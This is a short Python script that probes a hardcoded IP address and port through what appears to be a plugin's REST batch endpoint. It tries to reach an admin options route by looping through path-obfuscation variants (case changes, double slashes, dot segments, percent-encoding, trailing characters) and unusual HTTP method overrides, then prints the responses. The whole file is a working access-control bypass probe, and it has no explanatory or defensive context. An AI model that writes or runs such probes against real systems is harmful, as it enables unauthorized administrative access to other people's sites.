# -*- coding: utf-8 -*-
import json, requests, urllib3
urllib3.disable_warnings()
B = "http://110.42.47.164:32092/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def one(path, method=None, body=None, label=""):
    item = {"path": path}
    if method:
        item["method"] = method
    if body is not None:
        item["body"] = body
    r = S.post(B + "/batch", json={"requests": [item]}, timeout=30)
    try:
        d = r.json()["responses"][0]
        return d
    except Exception:
        return {"raw": r.text[:200]}


paths = [
    "/lp-json/lp/v2/admin/options",
    "/lp-json/lp/v2/Admin/options",
    "/lp-json/lp/v2/ADMIN/OPTIONS",
    "/lp-json/lp/v2/admin/options/",
    "/lp-json/lp/v2/admin//options",
    "/lp-json/lp/v2/./admin/options",
    "/lp-json/lp/v2/admin/./options",
    "/lp-json/lp/v2/admin/%6fptions",
    "/lp-json/lp/v2/admin/options%20",
    "/lp-json/lp/v2/admin/options?x=1",
    "/lp-json/lp/v2/admin/options#x",
    "/Lp-Json/lp/v2/admin/options",
]
meths = [None, "GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS", "get", "Get", "TRACE", "FOO"]
for p in paths:
    d = one(p)
    print("PATH %-46s -> %s %s" % (p, d.get("status"), json.dumps(d.get("body"), ensure_ascii=False)[:120]))
print()
for m in meths:
    d = one("/lp-json/lp/v2/admin/options", m)
    print("METH %-10s -> %s %s" % (m, d.get("status"), json.dumps(d.get("body"), ensure_ascii=False)[:120]))
